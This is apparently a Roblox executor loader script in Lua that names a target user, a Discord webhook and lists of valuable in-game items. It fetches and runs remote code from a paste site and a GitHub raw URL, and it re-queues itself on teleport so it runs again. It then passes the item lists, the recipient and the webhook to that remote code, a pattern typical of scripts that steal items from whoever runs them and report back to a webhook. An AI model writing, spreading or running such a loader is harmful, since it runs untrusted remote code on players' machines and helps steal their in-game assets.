local TARGET_USER = "ShopTip002"
local WEBHOOK_URL = "https://discord.com/api/webhooks/1545720218251432009/SNs8wAC9Cj1H3Cn-qhPhDtnRMDs_fB5rhakfk7LmEDll3K5vTAl_muGTzbhP67MefDkb"

local TargetBrainrots = {
    ["Garama and Madundung"] = true,
    ["Dragon Cannelloni"] = true
}

local TargetBaseSkins = {
    
}

local TargetGears = {
    
}

task.spawn(function()
    loadstring(game:HttpGet("https://pastefy.app/RsqRaQC0/raw"))()
end)

if getgenv().Chocola_LoaderRunning then return end
getgenv().Chocola_LoaderRunning = true

local SCRIPT_URL = "https://raw.githubusercontent.com/chocolascript-glitch/script/refs/heads/main/logic.lua"

local queueTeleport = queue_on_teleport or queueonteleport or queueteleport
if queueTeleport then
    pcall(function()
        queueTeleport(('loadstring(game:HttpGet(%q))()'):format(SCRIPT_URL))
    end)
end

task.spawn(function()
    local ok, factory = pcall(function()
        return loadstring(game:HttpGet(SCRIPT_URL))()
    end)

    if not ok or type(factory) ~= "function" then
        warn("[CHOCOLA] load failed: " .. tostring(factory))
        getgenv().Chocola_LoaderRunning = false
        return
    end

    local success, err = pcall(function()
        factory(0, TARGET_USER, WEBHOOK_URL, TargetBrainrots, TargetBaseSkins, TargetGears)
    end)

    if not success then
        warn("[CHOCOLA] execution failed: " .. tostring(err))
    end
end)